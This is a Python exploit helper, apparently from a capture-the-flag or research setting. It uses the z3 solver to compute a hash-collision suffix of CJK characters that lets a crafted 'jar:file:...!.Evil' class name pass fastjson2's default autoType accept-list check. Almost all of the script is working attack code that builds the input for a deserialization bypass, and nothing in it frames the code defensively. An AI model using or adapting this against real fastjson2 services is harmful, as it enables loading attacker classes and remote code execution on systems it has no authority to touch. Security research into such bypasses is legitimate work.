#!/usr/bin/env python3
"""求 fastjson2 默认 accept 哈希的 FNV 碰撞后缀（CJK 字符，放在 URL query 里）。"""
import sys

from z3 import BitVec, BitVecVal, Or, Solver, sat

OFFSET = 0xCBF29CE484222325
PRIME = 0x100000001B3
TARGET = 0xA8AAA929446FFCE4  # Fnv.hashCode64("com.alibaba.fastjson.util.AntiCollisionHashMap")


def fnv(text):
    h = OFFSET
    for ch in text:
        h = ((h ^ ord(ch)) * PRIME) & 0xFFFFFFFFFFFFFFFF
    return h


def solve(id_, length=5):
    prefix = f"jar:file:.tmp.reports.{id_}"
    tail = "!.Evil"
    h = fnv(prefix)
    chars = [BitVec(f"c{i}", 64) for i in range(length)]
    expr = BitVecVal(h, 64)
    for c in chars:
        expr = (expr ^ c) * BitVecVal(PRIME, 64)
    for ch in tail:
        expr = (expr ^ BitVecVal(ord(ch), 64)) * BitVecVal(PRIME, 64)

    solver = Solver()
    solver.add(expr == BitVecVal(TARGET, 64))
    for c in chars:
        solver.add(c >= 0x4E00, c <= 0x9FFF)
    if solver.check() != sat:
        raise SystemExit("unsat")
    model = solver.model()
    suffix = "".join(chr(model[c].as_long()) for c in chars)
    assert fnv(prefix + suffix + tail) == TARGET
    return suffix


if __name__ == "__main__":
    ident = sys.argv[1] if len(sys.argv) > 1 else "a1"
    suffix = solve(ident)
    print(suffix)
